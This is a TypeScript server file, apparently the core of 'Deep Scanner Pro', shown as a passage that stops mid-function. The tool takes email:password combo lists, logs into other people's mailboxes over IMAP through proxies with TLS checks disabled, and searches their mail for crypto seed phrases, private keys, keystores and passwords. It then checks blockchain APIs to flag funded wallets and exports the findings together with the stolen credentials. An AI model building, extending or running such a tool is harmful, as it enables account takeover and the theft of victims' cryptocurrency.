import express from 'express';
import http from 'http';
import { Server } from 'socket.io';
import path from 'path';
import { fileURLToPath } from 'url';
import dns from 'dns';
import { promisify } from 'util';
import fs from 'fs/promises';
import { ImapFlow } from 'imapflow';
import { simpleParser } from 'mailparser';
import * as bip39 from 'bip39';
import { Wallet } from 'ethers';
import { SocksProxyAgent } from 'socks-proxy-agent';
import { HttpsProxyAgent } from 'https-proxy-agent';
import archiver from 'archiver';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const DATABASE_FILE = path.join(__dirname, '../database.json');

const resolveMx = promisify(dns.resolveMx);

const app = express();
const server = http.createServer(app);
const io = new Server(server, { maxHttpBufferSize: 10e6 });

app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ limit: '50mb', extended: true }));
// Serve index.html explicitly — bypass all proxy/browser caches
app.get('/', (_req, res) => {
  res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate, max-age=0');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  res.setHeader('Surrogate-Control', 'no-store');
  res.sendFile(path.join(__dirname, '../public/index.html'));
});
app.use(express.static(path.join(__dirname, '../public')));

// In-memory database
let database: DatabaseEntry[] = [];
let activeScanCount = 0;

let scanStats: ScanStats = {
  totalAccounts: 0,
  completedAccounts: 0,
  totalFound: 0,
  startTime: new Date().toISOString(),
  successRate: 0,
  errorsCount: 0,
  emailsScanned: 0,
  currentFolder: '',
  currentEmail: ''
};

interface DatabaseEntry {
  id: string;
  email: string;
  credentials?: string;
  type: string;
  category: string;
  network?: string;
  data: string;
  sourceFolder: string;
  foundAt: string;
  validated: boolean;
  status: string;
  txChecked: boolean;
}

function categorizeFoundItem(type: string) {
  const privateTypes = new Set([
    'privateKeys','contextPrivKeys','xprvKeys','pemKeys','miniKeys',
    'bip38Keys','keystoreJson','solKeypair','base64Keys','wifKeys','jsonKeys'
  ]);
  const addressTypes = new Set([
    'addresses','btcAddresses','btcBech32','tronAddresses','ltcAddresses',
    'bchAddresses','dogeAddresses','xrpAddresses','dashAddresses','solAddresses'
  ]);
  const networkMap: Record<string, string> = {
    addresses: 'ETH',
    btcAddresses: 'BTC',
    btcBech32: 'BTC',
    tronAddresses: 'TRON',
    ltcAddresses: 'LTC',
    bchAddresses: 'BCH',
    dogeAddresses: 'DOGE',
    xrpAddresses: 'XRP',
    dashAddresses: 'DASH',
    solAddresses: 'SOL'
  };
  const category = type === 'seeds' ? 'Seed Phrase'
    : privateTypes.has(type) ? 'Private Key'
    : addressTypes.has(type) ? 'Address'
    : 'Other';
  return { category, network: networkMap[type] || '' };
}

interface ScanStats {
  totalAccounts: number;
  completedAccounts: number;
  totalFound: number;
  startTime: string;
  successRate: number;
  errorsCount: number;
  emailsScanned: number;
  currentFolder: string;
  currentEmail: string;
}

async function loadDatabase() {
  try {
    const json = await fs.readFile(DATABASE_FILE, 'utf-8');
    database = JSON.parse(json) as DatabaseEntry[];
    console.log(`[${new Date().toISOString()}] Loaded ${database.length} database records from disk`);
  } catch (err) {
    database = [];
  }
}

async function saveDatabase() {
  try {
    await fs.writeFile(DATABASE_FILE, JSON.stringify(database, null, 2), 'utf-8');
  } catch (err) {
    console.error('Failed to save database:', err);
  }
}

// REST API
app.get('/app/status', (_req, res) => {
  res.json({ status: 'ok', stats: scanStats, activeScans: activeScanCount });
});

app.get('/app/database', (_req, res) => {
  res.json({ data: database, total: database.length });
});

app.post('/app/database/clear', async (_req, res) => {
  database = [];
  try {
    await fs.unlink(DATABASE_FILE);
  } catch {
    // ignore if file does not exist
  }
  res.json({ success: true });
});

app.get('/app/launcher/shortcut.desktop', (req, res) => {
  const host = req.headers['x-forwarded-host'] || req.headers.host || 'localhost';
  const proto = (req.headers['x-forwarded-proto'] as string || 'http').split(',')[0].trim();
  const appUrl = `${proto}://${host}/`;
  const content = [
    '[Desktop Entry]',
    'Version=1.0',
    'Type=Application',
    'Name=Deep Scanner Pro',
    'Comment=Deep Scanner Pro — IMAP crypto scanner',
    `Exec=xdg-open "${appUrl}"`,
    'Icon=security-high',
    'Terminal=false',
    'Categories=Network;Security;',
    'StartupNotify=false',
  ].join('\n') + '\n';
  res.setHeader('Content-Type', 'application/octet-stream');
  res.setHeader('Content-Disposition', 'attachment; filename="DeepScannerPro.desktop"');
  res.send(content);
});

app.get('/app/launcher/start.sh', (req, res) => {
  const host = req.headers['x-forwarded-host'] || req.headers.host || 'localhost';
  const proto = (req.headers['x-forwarded-proto'] as string || 'http').split(',')[0].trim();
  const appUrl = `${proto}://${host}/`;
  const content = `#!/bin/bash\nxdg-open "${appUrl}"\n`;
  res.setHeader('Content-Type', 'application/octet-stream');
  res.setHeader('Content-Disposition', 'attachment; filename="start-deep-scanner.sh"');
  res.send(content);
});

app.get('/app/download/project', (req, res) => {
  const root = path.resolve(__dirname, '..');
  res.setHeader('Content-Type', 'application/zip');
  res.setHeader('Content-Disposition', 'attachment; filename="DeepScannerPro.zip"');

  const archive = archiver('zip', { zlib: { level: 9 } });
  archive.on('error', (err) => { res.status(500).end(); console.error(err); });
  archive.pipe(res);

  // src
  archive.file(path.join(root, 'src/server.ts'),    { name: 'src/server.ts' });
  // public
  archive.file(path.join(root, 'public/index.html'), { name: 'public/index.html' });
  // package.json
  archive.file(path.join(root, 'package.json'),      { name: 'package.json' });
  // tsconfig
  archive.file(path.join(root, 'tsconfig.json'),     { name: 'tsconfig.json' });

  // README with quick-start
  const readme = [
    '# Deep Scanner Pro',
    '',
    '## Быстрый старт',
    '',
    '1. Установи Node.js 20+ и pnpm (`npm i -g pnpm`)',
    '2. `pnpm install`',
    '3. `pnpm run dev`',
    '4. Открой http://localhost:3000',
    '',
    '## Файлы',
    '- `src/server.ts`   — сервер (Express + Socket.IO + IMAP)',
    '- `public/index.html` — весь UI',
    '- `package.json`    — зависимости',
  ].join('\n');
  archive.append(readme, { name: 'README.md' });

  // start script
  const sh = '#!/bin/bash\ncd "$(dirname "$0")"\npnpm install\nPORT=3000 pnpm run dev\n';
  archive.append(sh, { name: 'start.sh' });

  archive.finalize();
});

app.get('/app/database/export', (req, res) => {
  const fmt = (req.query?.format as string) || 'csv';
  if (fmt === 'json') {
    res.setHeader('Content-Type', 'application/json');
    res.setHeader('Content-Disposition', 'attachment; filename=scanner_results.json');
    res.send(JSON.stringify(database, null, 2));
  } else if (fmt === 'txt') {
    const lines = database.map(r => `[${r.type.toUpperCase()}] ${r.data}  (email: ${r.email})`).join('\n');
    res.setHeader('Content-Type', 'text/plain; charset=utf-8');
    res.setHeader('Content-Disposition', 'attachment; filename=scanner_results.txt');
    res.send(lines || 'No data');
  } else {
    const csv = convertToCSV(database);
    res.setHeader('Content-Type', 'text/csv');
    res.setHeader('Content-Disposition', 'attachment; filename=scanner_results.csv');
    res.send(csv);
  }
});

// ─── Patterns ────────────────────────────────────────────────────────────────
// BIP39 seed phrases: only exact word counts 12/15/18/21/24, horizontal space
// Uses alternation so the engine can't "slide" through partial counts
const SEED_ALT = [12, 15, 18, 21, 24]
  .map(n => `(?:[a-z]{3,8}[ \\t]+){${n - 1}}[a-z]{3,8}`)
  .join('|');

const DEFAULT_PATTERNS: Record<string, RegExp> = {
  // BIP39 mnemonic (12 / 15 / 18 / 21 / 24 words)
  seeds: new RegExp(`\\b(?:${SEED_ALT})\\b`, 'gi'),

  // Ethereum/EVM private key — 64 hex chars, NOT part of a longer hex string
  privateKeys: /(?<![a-fA-F0-9])(?:0x)?([a-fA-F0-9]{64})(?![a-fA-F0-9])/g,

  // Context-aware: hex key near keyword hints (catches "privateKey": "abc...", priv_key=abc...)
  contextPrivKeys: /(?:private[\s_-]?key|priv[\s_-]?key|secret[\s_-]?key|signing[\s_-]?key|account[\s_-]?key|wallet[\s_-]?key|eth[\s_-]?key|raw[\s_-]?key)[\s\S]{0,30}(?:0x)?([a-fA-F0-9]{64})/gi,

  // BIP32 extended private / public keys (xprv / xpub / zprv / zxpub / yprv)
  xprvKeys: /\b(?:xprv|xpub|zprv|zpub|yprv|ypub|tprv|tpub)[1-9A-HJ-NP-Za-km-z]{107,108}\b/g,

  // PEM-encoded private keys (EC, RSA, plain)
  pemKeys: /-----BEGIN (?:EC |RSA |ENCRYPTED |OPENSSH )?PRIVATE KEY-----[\s\S]{10,3000}?-----END (?:EC |RSA |ENCRYPTED |OPENSSH )?PRIVATE KEY-----/g,

  // Bitcoin Minikey (22 or 30 chars, starts with S, passes SHA256 check)
  miniKeys: /\bS[0-9A-Za-z]{21}\b|\bS[0-9A-Za-z]{29}\b/g,

  // BIP38 encrypted private key — starts with 6P, 58 base58 chars
  bip38Keys: /\b6P[1-9A-HJ-NP-Za-km-z]{56}\b/g,

  // Ethereum Keystore JSON (version 3 wallet file)
  keystoreJson: /\{[^{}]{0,200}"version"\s*:\s*3[^{}]{0,500}"ciphertext"\s*:\s*"[a-fA-F0-9]{64,}"[^{}]{0,500}\}/g,

  // Solana full keypair export (Phantom/Solflare) — base58, 87-88 chars
  solKeypair: /\b[1-9A-HJ-NP-Za-km-z]{87,88}\b/g,

  // Base64-encoded private key (32 bytes = 44 base64 chars) near keyword hints
  base64Keys: /(?:private[\s_-]?key|secret[\s_-]?key|signing[\s_-]?key|priv[\s_-]?key)[\s\S]{0,30}([A-Za-z0-9+\/]{43}=)/gi,

  // Ethereum/EVM address — require 0x prefix to avoid false hits inside private keys
  addresses: /\b0x[a-fA-F0-9]{40}\b/g,

  // Bitcoin legacy (P2PKH / P2SH) — base58, starts with 1 or 3
  btcAddresses: /\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b/g,

  // Bitcoin SegWit bech32 — bc1…
  btcBech32: /\bbc1[a-z0-9]{39,59}\b/g,

  // Tron addresses — start with T, 34 base58 chars total
  tronAddresses: /\bT[1-9A-HJ-NP-Za-km-z]{33}\b/g,

  // Litecoin — starts with L or M (legacy) or ltc1 (bech32)
  ltcAddresses: /\b(?:[LM][a-km-zA-HJ-NP-Z1-9]{26,33}|ltc1[a-z0-9]{39,59})\b/g,

  // Bitcoin Cash — cashaddr format (q/p prefix) or legacy
  bchAddresses: /\b(?:bitcoincash:)?(?:q|p)[a-z0-9]{41}\b/gi,

  // Dogecoin — starts with D
  dogeAddresses: /\bD[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}\b/g,

  // XRP / Ripple — starts with r, 25-34 chars
  xrpAddresses: /\br[1-9A-HJ-NP-Za-km-z]{24,34}\b/g,

  // Dash — starts with X
  dashAddresses: /\bX[1-9A-HJ-NP-Za-km-z]{33}\b/g,

  // Solana — base58, 32-44 chars (no 0/O/I/l)
  solAddresses: /\b[1-9A-HJ-NP-Za-km-z]{43,44}\b/g,

  // WIF private keys (uncompressed 5…, compressed K… / L…)
  wifKeys: /\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/g,

  // Key-value secrets in JSON / YAML / .env / JS objects
  jsonKeys: /["'`]?(?:privateKey|private_key|privkey|priv_key|secretKey|secret_key|secret|seed|seedPhrase|seed_phrase|mnemonic|mnemonic_phrase|recovery_phrase|backup_phrase|recoveryKey|wallet(?:Key|_key|_seed)?|wif|xprv|xpub|password|passwd)["'`]?\s*[:=]\s*["'`]([^"'`\r\n]{8,})["'`]/gi,
};

// ─── Validators ──────────────────────────────────────────────────────────────

function validateEmail(email: string): boolean {
  // RFC 5321 simplified — local@domain.tld, no leading/trailing dots
  return /^[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}$/.test(email);
}

function validatePrivateKey(key: string): boolean {
  const k = key.replace(/^0x/i, '').toLowerCase();
  if (!/^[a-f0-9]{64}$/.test(k)) return false;
  // Reject all-zero / all-f (null / max) keys
  if (k === '0'.repeat(64) || k === 'f'.repeat(64)) return false;
  // Reject trivially sequential keys (0000…0001, 0000…0002, etc.)
  if (/^0{60}[0-9a-f]{4}$/.test(k)) return false;
  return true;
}

function validateEthAddress(addr: string): boolean {
  const a = addr.replace(/^0x/i, '');
  if (!/^[a-fA-F0-9]{40}$/.test(a)) return false;
  // Reject zero address
  if (a === '0'.repeat(40)) return false;
  // Reject addresses that look like integers padded to 40 chars (common ABI artifacts)
  if (/^0{24}/.test(a)) return false;
  return true;
}

function validateBtcAddress(addr: string): boolean {
  // Base58 character set check + rough length range
  if (!/^[13][a-km-zA-HJ-NP-Z1-9]{25,34}$/.test(addr) &&
      !/^bc1[a-z0-9]{39,59}$/.test(addr)) return false;
  return true;
}

function validateTronAddress(addr: string): boolean {
  return /^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(addr);
}

function validateWif(key: string): boolean {
  return /^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$/.test(key);
}

function validateSeed(seed: string): boolean {
  const normalised = seed.toLowerCase().trim().replace(/\s+/g, ' ');
  const words = normalised.split(' ');
  // Fast pre-check: valid BIP39 word counts
  if (![12, 15, 18, 21, 24].includes(words.length)) return false;
  // Every word must be 3–8 lowercase letters
  if (!words.every(w => /^[a-z]{3,8}$/.test(w))) return false;
  // Full BIP39 wordlist + checksum verification
  return bip39.validateMnemonic(normalised);
}

function validateBip38(key: string): boolean {
  return /^6P[1-9A-HJ-NP-Za-km-z]{56}$/.test(key.trim());
}
function validateKeystoreJson(data: string): boolean {
  return data.includes('"version"') && data.includes('"ciphertext"') && data.includes('3');
}
function validateSolKeypair(key: string): boolean {
  return /^[1-9A-HJ-NP-Za-km-z]{87,88}$/.test(key.trim());
}
function validateBase64Key(data: string): boolean {
  const b64 = data.match(/([A-Za-z0-9+\/]{43}=)/);
  return !!b64;
}

function validateXprv(key: string): boolean {
  return /^(?:xprv|xpub|zprv|zpub|yprv|ypub|tprv|tpub)[1-9A-HJ-NP-Za-km-z]{107,108}$/.test(key.trim());
}
function validatePem(key: string): boolean {
  return key.includes('BEGIN') && key.includes('PRIVATE KEY') && key.includes('END');
}
function validateMiniKey(key: string): boolean {
  return /^S[0-9A-Za-z]{21}$/.test(key) || /^S[0-9A-Za-z]{29}$/.test(key);
}
function validateContextPrivKey(data: string): boolean {
  const hexMatch = data.match(/([a-fA-F0-9]{64})/);
  if (!hexMatch) return false;
  return validatePrivateKey(hexMatch[1]);
}

function validateFoundItem(data: string, type: string): boolean {
  switch (type) {
    case 'privateKeys':      return validatePrivateKey(data);
    case 'contextPrivKeys':  return validateContextPrivKey(data);
    case 'xprvKeys':         return validateXprv(data);
    case 'pemKeys':          return validatePem(data);
    case 'miniKeys':         return validateMiniKey(data);
    case 'bip38Keys':        return validateBip38(data);
    case 'keystoreJson':     return validateKeystoreJson(data);
    case 'solKeypair':       return validateSolKeypair(data);
    case 'base64Keys':       return validateBase64Key(data);
    case 'addresses':        return validateEthAddress(data);
    case 'seeds':            return validateSeed(data);
    case 'btcAddresses':     return validateBtcAddress(data);
    case 'btcBech32':        return validateBtcAddress(data);
    case 'tronAddresses':    return validateTronAddress(data);
    case 'wifKeys':          return validateWif(data);
    default:                 return !!data && data.length > 4;
  }
}

function convertToCSV(data: DatabaseEntry[]): string {
  if (!data.length) return 'No data';
  const headers = ['id', 'email', 'type', 'data', 'sourceFolder', 'foundAt', 'validated', 'status'];
  const rows = data.map(r =>
    headers.map(h => {
      const v = String((r as any)[h] ?? '');
      return v.includes(',') || v.includes('"') ? `"${v.replace(/"/g, '""')}"` : v;
    }).join(',')
  );
  return [headers.join(','), ...rows].join('\n');
}

// ─── Deep TX Validation ───────────────────────────────────────────────────────

function deriveEthAddress(hexKey: string): string | null {
  try {
    const key = hexKey.startsWith('0x') ? hexKey : '0x' + hexKey;
    return new Wallet(key).address;
  } catch { return null; }
}

async function hasTxEth(address: string): Promise<boolean> {
  try {
    const r = await fetch(`https://api.blockchair.com/ethereum/dashboards/address/${address}?limit=1`, { signal: AbortSignal.timeout(8000) });
    if (!r.ok) return false;
    const j: any = await r.json();
    return (j?.data?.[address.toLowerCase()]?.address?.transaction_count ?? 0) > 0;
  } catch { return false; }
}

async function hasTxBlockchair(coin: string, address: string): Promise<boolean> {
  try {
    const r = await fetch(`https://api.blockchair.com/${coin}/dashboards/address/${address}?limit=1`, { signal: AbortSignal.timeout(8000) });
    if (!r.ok) return false;
    const j: any = await r.json();
    const key = Object.keys(j?.data ?? {})[0];
    return (j?.data?.[key]?.address?.transaction_count ?? 0) > 0;
  } catch { return false; }
}

async function hasTxTron(address: string): Promise<boolean> {
  try {
    const r = await fetch(`https://apilist.tronscanapi.com/api/accountv2?address=${address}`, { signal: AbortSignal.timeout(8000) });
    if (!r.ok) return false;
    const j: any = await r.json();
    return (j?.transactions ?? 0) > 0;
  } catch { return false; }
}

async function hasTxXrp(address: string): Promise<boolean> {
  try {
    const r = await fetch(`https://api.xrpscan.com/api/v1/account/${address}`, { signal: AbortSignal.timeout(8000) });
    if (!r.ok) return false;
    const j: any = await r.json();
    return !j?.error && (j?.TxnCount ?? 0) > 0;
  } catch { return false; }
}

async function hasTxSol(address: string): Promise<boolean> {
  try {
    const r = await fetch('https://api.mainnet-beta.solana.com', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getSignaturesForAddress', params: [address, { limit: 1 }] }),
      signal: AbortSignal.timeout(8000)
    });
    if (!r.ok) return false;
    const j: any = await r.json();
    return Array.isArray(j?.result) && j.result.length > 0;
  } catch { return false; }
}

async function deepCheckPrivKey(data: string, type: string): Promise<'good' | 'bad' | 'skip'> {
  try {
    if (type === 'privateKeys' || type === 'contextPrivKeys') {
      const hexMatch = data.match(/([a-fA-F0-9]{64})/);
      if (!hexMatch) return 'bad';
      const addr = deriveEthAddress(hexMatch[1]);
      if (!addr) return 'bad';
      return (await hasTxEth(addr)) ? 'good' : 'bad';
    }
    if (type === 'addresses') {
      return (await hasTxEth(data)) ? 'good' : 'bad';
    }
    if (type === 'btcAddresses' || type === 'btcBech32') {
      return (await hasTxBlockchair('bitcoin', data)) ? 'good' : 'bad';
    }
    if (type === 'tronAddresses') {
      return (await hasTxTron(data)) ? 'good' : 'bad';
    }
    if (type === 'ltcAddresses') {
      return (await hasTxBlockchair('litecoin', data)) ? 'good' : 'bad';
    }
    if (type === 'bchAddresses') {
      return (await hasTxBlockchair('bitcoin-cash', data)) ? 'good' : 'bad';
    }
    if (type === 'dogeAddresses') {
      return (await hasTxBlockchair('dogecoin', data)) ? 'good' : 'bad';
    }
    if (type === 'xrpAddresses') {
      return (await hasTxXrp(data)) ? 'good' : 'bad';
    }
    if (type === 'dashAddresses') {
      return (await hasTxBlockchair('dash', data)) ? 'good' : 'bad';
    }
    if (type === 'solAddresses' || type === 'solKeypair') {
      return (await hasTxSol(data)) ? 'good' : 'bad';
    }
  } catch { /* fall through */ }
  return 'skip'; // type not covered — keep without tx check
}

async function checkEmailOnline(email: string): Promise<boolean> {
  try {
    const domain = email.split('@')[1];
    if (!domain) return false;
    const mx = await resolveMx(domain);
    return mx && mx.length > 0;
  } catch { return false; }
}

function parseEmailPasswordFile(content: string): { email: string; password: string }[] {
  return content.split('\n')
    .filter(l => l.trim())
    .map(line => {
      const [email, ...rest] = line.split(':');
      return { email: email.trim(), password: rest.join(':').trim() };
    })
    .filter(e => validateEmail(e.email) && e.password);
}

function broadcastStats() {
  io.emit('updateStats', { stats: scanStats });
}

function withTimeout<T>(promise: Promise<T>, ms: number, errorMessage: string): Promise<T> {
  return Promise.race([
    promise,
    new Promise<T>((_, reject) => setTimeout(() => reject(new Error(errorMessage)), ms))
  ]) as Promise<T>;
}

async function processMessageBatch(
  client: ImapFlow,
  folder: string,
  uids: string[],
  patterns: Record<string, RegExp>,
  options: any,
  email: string,
  credentials: string,
  socket: any
): Promise<DatabaseEntry[]> {
  const found: DatabaseEntry[] = [];
  if (!uids.length) return found;

  const range = uids.join(',');

  try {
    for await (const msg of client.fetch(range, { source: true }, { uid: true })) {
      if ((socket as any).scanCancelled) break;
      try {
        const parsed = await simpleParser(msg.source);
        const content = [parsed.subject, parsed.text, parsed.html ?? ''].join(' ');

        scanStats.emailsScanned++;
        socket.emit('terminalLog', {
          level: 'info',
          msg: `  📧 Письмо UID:${msg.uid} [${folder}] тема: ${(parsed.subject || '(без темы)').substring(0, 50)}`
        });

        for (const [type, regex] of Object.entries(patterns)) {
          regex.lastIndex = 0;
          const matches = content.match(regex);
          if (!matches) continue;
          for (const match of matches) {
            if ((socket as any).scanCancelled) break;
            if (options.validateFound && !validateFoundItem(match, type)) continue;

            let status = 'verified';
            if (options.checkTransactions) {
              socket.emit('terminalLog', { level: 'info', msg: `  🔍 Проверка транзакций для [${type}]…` });
              const txResult = await deepCheckPrivKey(match, type);
              if (txResult === 'bad') {
                socket.emit('terminalLog', { level: 'warn', msg: `  ❌ BAD (нет транзакций): ${match.substring(0, 40)}` });
                continue; // discard — no transactions
              }
              status = txResult === 'good' ? 'good' : 'verified';
              if (txResult === 'good') {
                socket.emit('terminalLog', { level: 'success', msg: `  ✅ GOOD (есть транзакции): ${match.substring(0, 40)}` });
              }
            }

            const { category, network } = categorizeFoundItem(type);
            const entry: DatabaseEntry = {
              id: Math.random().toString(36).slice(2, 11),
              type,
              category,
              network: network || undefined,
              data: match,
              sourceFolder: folder,
              validated: true,
              email,
              credentials,
              foundAt: new Date().toISOString(),
              status,
              txChecked: Boolean(options.checkTransactions)
            };
            found.push(entry);
            scanStats.totalFound++;
            socket.emit('foundData', { type: type.toUpperCase(), preview: match.substring(0, 30) + (match.length > 30 ? '…' : '') });
            socket.emit('terminalLog', { level: 'success', msg: `  🔑 НАЙДЕНО [${type.toUpperCase()}]: ${match.substring(0, 40)}…` });
            broadcastStats();
          }
        }
      } catch (err) {
        scanStats.errorsCount++;
        socket.emit('terminalLog', { level: 'warn', msg: `  ⚠️ Ошибка парсинга письма: ${(err as Error).message}` });
        continue;
      }
      if ((socket as any).scanCancelled) break;
    }
  } catch (err) {
    scanStats.errorsCount++;
    socket.emit('terminalLog', { level: 'warn', msg: `  ⚠️ Ошибка чтения писем: ${(err as Error).message}` });
  }
  return found;
}

// ─── Server-side IMAP map (mirrors client) ───────────────────────────────────
const SERVER_IMAP_MAP: Record<string, { host: string; port: number }> = {
  'online.de':      { host: 'imap.online.de',          port: 993 },
  'gmail.com':      { host: 'imap.gmail.com',           port: 993 },
  'googlemail.com': { host: 'imap.gmail.com',           port: 993 },
  'outlook.com':    { host: 'outlook.office365.com',    port: 993 },
  'hotmail.com':    { host: 'outlook.office365.com',    port: 993 },
  'hotmail.de':     { host: 'outlook.office365.com',    port: 993 },
  'live.com':       { host: 'outlook.office365.com',    port: 993 },
  'live.de':        { host: 'outlook.office365.com',    port: 993 },
  'msn.com':        { host: 'outlook.office365.com',    port: 993 },
  'yahoo.com':      { host: 'imap.mail.yahoo.com',      port: 993 },
  'yahoo.de':       { host: 'imap.mail.yahoo.com',      port: 993 },
  'ymail.com':      { host: 'imap.mail.yahoo.com',      port: 993 },
  'gmx.de':         { host: 'imap.gmx.net',             port: 993 },
  'gmx.net':        { host: 'imap.gmx.net',             port: 993 },
  'gmx.at':         { host: 'imap.gmx.net',             port: 993 },
  'gmx.com':        { host: 'imap.gmx.com',             port: 993 },
  'web.de':         { host: 'imap.web.de',              port: 993 },
  't-online.de':    { host: 'secureimap.t-online.de',   port: 993 },
  'freenet.de':     { host: 'mx.freenet.de',            port: 993 },
  'arcor.de':       { host: 'imap.arcor.de',            port: 993 },
  'vodafone.de':    { host: 'imap.arcor.de',            port: 993 },
  '1und1.de':       { host: 'imap.1und1.de',            port: 993 },
  'mail.ru':        { host: 'imap.mail.ru',             port: 993 },
  'inbox.ru':       { host: 'imap.mail.ru',             port: 993 },
  'list.ru':        { host: 'imap.mail.ru',             port: 993 },
  'bk.ru':          { host: 'imap.mail.ru',             port: 993 },
  'yandex.ru':      { host: 'imap.yandex.ru',           port: 993 },
  'ya.ru':          { host: 'imap.yandex.ru',           port: 993 },
  'yandex.com':     { host: 'imap.yandex.com',          port: 993 },
  'rambler.ru':     { host: 'imap.rambler.ru',          port: 993 },
  'icloud.com':     { host: 'imap.mail.me.com',         port: 993 },
  'me.com':         { host: 'imap.mail.me.com',         port: 993 },
  'mac.com':        { host: 'imap.mail.me.com',         port: 993 },
  'libero.it':      { host: 'imapmail.libero.it',       port: 993 },
  'orange.fr':      { host: 'imap.orange.fr',           port: 993 },
  'laposte.net':    { host: 'imap.laposte.net',         port: 993 },
  'sfr.fr':         { host: 'imap.sfr.fr',              port: 993 },
  'free.fr':        { host: 'imap.free.fr',             port: 993 },
  'btinternet.com': { host: 'imap.btinternet.com',      port: 993 },
  'sky.com':        { host: 'imap.sky.com',             port: 993 },
  'ntlworld.com':   { host: 'imap.ntlworld.com',        port: 993 },
  'talktalk.net':   { host: 'imap.talktalk.net',        port: 993 },
  'wp.pl':          { host: 'imap.wp.pl',               port: 993 },
  'onet.pl':        { host: 'imap.poczta.onet.pl',      port: 993 },
  'seznam.cz':      { host: 'imap.seznam.cz',           port: 993 },
  'ukr.net':        { host: 'imap.ukr.net',             port: 993 },
  'i.ua':           { host: 'imap.i.ua',                port: 993 },
  'meta.ua':        { host: 'imap.meta.ua',             port: 993 },
  'zoho.com':       { host: 'imap.zoho.com',            port: 993 },
  'aol.com':        { host: 'imap.aol.com',             port: 993 },
};

function resolveImap(email: string, providedHost: string, providedPort: string): { host: string; port: number } {
  const domain = email.split('@')[1]?.toLowerCase() || '';
  // If client sent 'auto' or nothing, or client sent same as default field, detect server-side
  if (!providedHost || providedHost === 'auto') {
    const cfg = SERVER_IMAP_MAP[domain];
    return cfg ?? { host: `imap.${domain}`, port: 993 };
  }
  return { host: providedHost, port: parseInt(providedPort) || 993 };
}

async function performScan(socket: any, scanData: any) {
  let client: ImapFlow | null = null;
  activeScanCount++;
  (socket as any).scanCancelled = false;
  const isCancelled = () => !!(socket as any).scanCancelled;
  try {
    const {
      email, password, imapServer, imapPort,
      folders, threadsCount = 3,
      customPattern, searchTypes, options,
      bypassConfig,
      dateFilterMode,
      dateStart, dateEnd,
      countMode,
      emailCount,
    } = scanData;

    if (!validateEmail(email)) { socket.emit('scanError', { message: 'Неверный email адрес' }); return; }
    if (!password || password.length < 1) { socket.emit('scanError', { message: 'Пароль обязателен' }); return; }
    if (customPattern) {
      try { new RegExp(customPattern); } catch (e) {
        socket.emit('scanError', { message: `Неверный regex: ${(e as Error).message}` }); return;
      }
    }

    // Auto-detect IMAP if not provided or flagged 'auto'
    const imap = resolveImap(email, imapServer, imapPort);

    scanStats.currentEmail = email;
    if (!scanStats.totalAccounts || scanStats.totalAccounts <= scanStats.completedAccounts) {
      scanStats.totalAccounts = scanStats.completedAccounts + 1;
    }
    broadcastStats();

    socket.emit('terminalLog', { level: 'info', msg: `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━` });
    socket.emit('terminalLog', { level: 'info', msg: `🚀 Начало сканирования: ${email}` });
    socket.emit('terminalLog', { level: 'info', msg: `⚡ Потоков: ${threadsCount}  |  IMAP: ${imap.host}:${imap.port}` });

    const isOnline = await checkEmailOnline(email);
    socket.emit('terminalLog', { level: isOnline ? 'success' : 'warn', msg: `🌐 Домен ${isOnline ? '✓ найден' : '⚠ не найден (продолжаем)'}` });
    socket.emit('scanStatus', { message: `${isOnline ? '✓' : '⚠️'} Домен email ${isOnline ? 'найден' : 'не найден'}` });

    const imapConfig: any = {
      host: imap.host,
      port: imap.port,
      secure: imap.port === 993 || imap.port === 465,
      auth: { user: email, pass: password },
      logger: false,
      tls: { rejectUnauthorized: false }
    };

    if (bypassConfig?.useProxy && bypassConfig.proxyList?.length > 0) {
      const proxy = bypassConfig.proxyList[0].trim();
      socket.emit('terminalLog', { level: 'info', msg: `🌐 Прокси: ${proxy}` });
      if (proxy.startsWith('socks')) {
        imapConfig.agent = new SocksProxyAgent(proxy);
      } else {
        imapConfig.agent = new HttpsProxyAgent(proxy);
      }
    }

    socket.emit('terminalLog', { level: 'info', msg: `⏳ Подключение к ${imapServer}:${imapPort}…` });
    socket.emit('scanStatus', { message: '⏳ Подключение к IMAP…' });

    client = new ImapFlow(imapConfig);
    await client.connect();
    socket.emit('terminalLog', { level: 'success', msg: `✓ Авторизация успешна` });
    socket.emit('scanStatus', { message: '✓ Авторизация успешна' });

    const patterns: Record<string, RegExp> = {};
    if (searchTypes.seeds)         patterns.seeds         = new RegExp(DEFAULT_PATTERNS.seeds.source,         'gi');
    if (searchTypes.privateKeys)   patterns.privateKeys   = new RegExp(DEFAULT_PATTERNS.privateKeys.source,   'g');
    if (searchTypes.addresses)     patterns.addresses     = new RegExp(DEFAULT_PATTERNS.addresses.source,     'g');
    if (searchTypes.btcAddresses)  patterns.btcAddresses  = new RegExp(DEFAULT_PATTERNS.btcAddresses.source,  'g');
    if (searchTypes.btcBech32)     patterns.btcBech32     = new RegExp(DEFAULT_PATTERNS.btcBech32.source,     'g');
    if (searchTypes.tronAddresses) patterns.tronAddresses = new RegExp(DEFAULT_PATTERNS.tronAddresses.source, 'g');
    if (searchTypes.contextPrivKeys) patterns.contextPrivKeys = new RegExp(DEFAULT_PATTERNS.contextPrivKeys.source, 'gi');
    if (searchTypes.xprvKeys)        patterns.xprvKeys        = new RegExp(DEFAULT_PATTERNS.xprvKeys.source,        'g');
    if (searchTypes.pemKeys)         patterns.pemKeys         = new RegExp(DEFAULT_PATTERNS.pemKeys.source,         'g');
    if (searchTypes.miniKeys)        patterns.miniKeys        = new RegExp(DEFAULT_PATTERNS.miniKeys.source,        'g');
    if (searchTypes.bip38Keys)       patterns.bip38Keys       = new RegExp(DEFAULT_PATTERNS.bip38Keys.source,       'g');
    if (searchTypes.keystoreJson)    patterns.keystoreJson    = new RegExp(DEFAULT_PATTERNS.keystoreJson.source,    'g');
